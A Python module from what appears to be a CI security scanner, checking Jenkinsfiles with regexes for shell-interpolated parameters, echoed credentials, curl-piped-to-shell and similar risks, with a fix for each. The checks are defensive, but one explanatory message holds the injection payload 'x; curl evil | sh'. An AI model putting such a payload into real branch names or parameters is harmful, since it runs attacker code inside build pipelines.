"""Jenkinsfile checks: regex over lines, no Groovy parser."""

from __future__ import annotations

import re

from .base import CURL_PIPE, Hit, RepoFacts, find, hit, indent, register, repl, untagged_image

register(
    "jenkins",
    [
        (
            "jenkins.sh-interpolated-params",
            "high",
            "Parameter or branch name pasted into a shell command",
        ),
        ("jenkins.credentials-echoed", "high", "Credential printed to the log"),
        ("jenkins.agent-any", "medium", "Pipeline runs on any agent"),
        ("jenkins.curl-pipe-shell", "high", "Downloaded script piped into a shell"),
        ("jenkins.image-latest", "medium", "Image by latest"),
        ("jenkins.no-timeout", "low", "Pipeline without a timeout"),
    ],
)

_SH = re.compile(r"\b(?:sh|bat|powershell|pwsh)\s*\(?\s*(?:script:\s*)?(\"\"\"|\")")
_INTERP = re.compile(
    r"\$\{?(?:params\.\w+|env\.(?:CHANGE_\w+|BRANCH_NAME|GIT_BRANCH|TAG_NAME)|BRANCH_NAME|CHANGE_\w+|GIT_BRANCH)"
)
_BOUND = re.compile(
    r"(?:variable|usernameVariable|passwordVariable)\s*:\s*['\"](\w+)['\"]|\b(\w+)\s*=\s*credentials\("
)


def scan_file(path: str, text: str, facts: RepoFacts) -> list[Hit]:
    lines = text.split("\n")
    out: list[Hit] = []
    names = {a or b for a, b in _BOUND.findall(text)}
    echo = (
        re.compile(rf"\b(?:echo|println|print)\b.*\$\{{?(?:{'|'.join(map(re.escape, names))})\b")
        if names
        else None
    )
    in_triple = False
    for i, line in enumerate(lines):
        if line.lstrip().startswith("//"):
            continue
        m = None if in_triple else _SH.search(line)
        if in_triple or m:
            if _INTERP.search(line):
                out.append(
                    hit(
                        "jenkins.sh-interpolated-params",
                        path,
                        i,
                        "Groovy pastes the value into the command before the shell sees it, so a "
                        "branch name or parameter like `x; curl evil | sh` runs as a command.",
                        line,
                        steps="Use single quotes around the command and read the value from the "
                        'environment (`environment { P = "${params.P}" }`, then `sh \'tool "$P"\'`).',
                    )
                )
            if in_triple:
                in_triple = '"""' not in line
            else:
                in_triple = m[1] == '"""' and line.count('"""') == 1
        if echo and echo.search(line) and not re.search(r"[|>]\s*\S", line[line.find("echo") :]):
            out.append(
                hit(
                    "jenkins.credentials-echoed",
                    path,
                    i,
                    "A credential printed to the log can be read by everyone who can open the "
                    "build, and logs are often kept for months.",
                    line,
                    steps="Remove this line. Masking hides exact matches only, so never print "
                    "the value, or a part of it.",
                )
            )
        if re.match(r"^\s*agent\s+any\b", line):
            out.append(
                hit(
                    "jenkins.agent-any",
                    path,
                    i,
                    "Any agent can pick up this job, including ones that hold credentials or "
                    "network access for other teams.",
                    line,
                    steps="Name the agent: `agent { label 'build' }`, or a container with "
                    "`agent { docker { image '...' } }`.",
                )
            )
        if CURL_PIPE.search(line):
            out.append(
                hit(
                    "jenkins.curl-pipe-shell",
                    path,
                    i,
                    "Running a downloaded script straight in a shell runs whatever the server "
                    "sends that day, with the rights of this job.",
                    line,
                    steps="Download the script in a step of its own, check its checksum or "
                    "signature, then run the file. Better: use a pinned release.",
                )
            )
        im = re.search(r"\bimage\s+['\"]([^'\"]+)['\"]", line)
        if im and untagged_image(im[1]):
            out.append(
                hit(
                    "jenkins.image-latest",
                    path,
                    i,
                    "`latest` changes without notice, so a build that passed yesterday can "
                    "break or pull something new today.",
                    line,
                    steps="Use a fixed version tag, better a digest: `image 'name@sha256:...'`.",
                )
            )

    pipe = find(lines, r"^\s*pipeline\s*\{")
    if pipe is not None and "timeout(" not in text:
        opt = find(lines, r"^\s*options\s*\{", pipe)
        if opt is not None:
            at, pad = opt, " " * (indent(lines[opt]) + 4)
            new = f"{lines[opt].rstrip(chr(13))}\n{pad}timeout(time: 30, unit: 'MINUTES')"
        else:
            at, pad = pipe, " " * (indent(lines[pipe]) + 4)
            new = (
                f"{lines[pipe].rstrip(chr(13))}\n{pad}options {{\n{pad}    "
                f"timeout(time: 30, unit: 'MINUTES')\n{pad}}}"
            )
        out.append(
            hit(
                "jenkins.no-timeout",
                path,
                pipe,
                "A stuck build holds an executor until someone notices.",
                lines[pipe],
                [repl(path, text, at, new)],
                "Add `options { timeout(time: 30, unit: 'MINUTES') }`.",
            )
        )
    return out
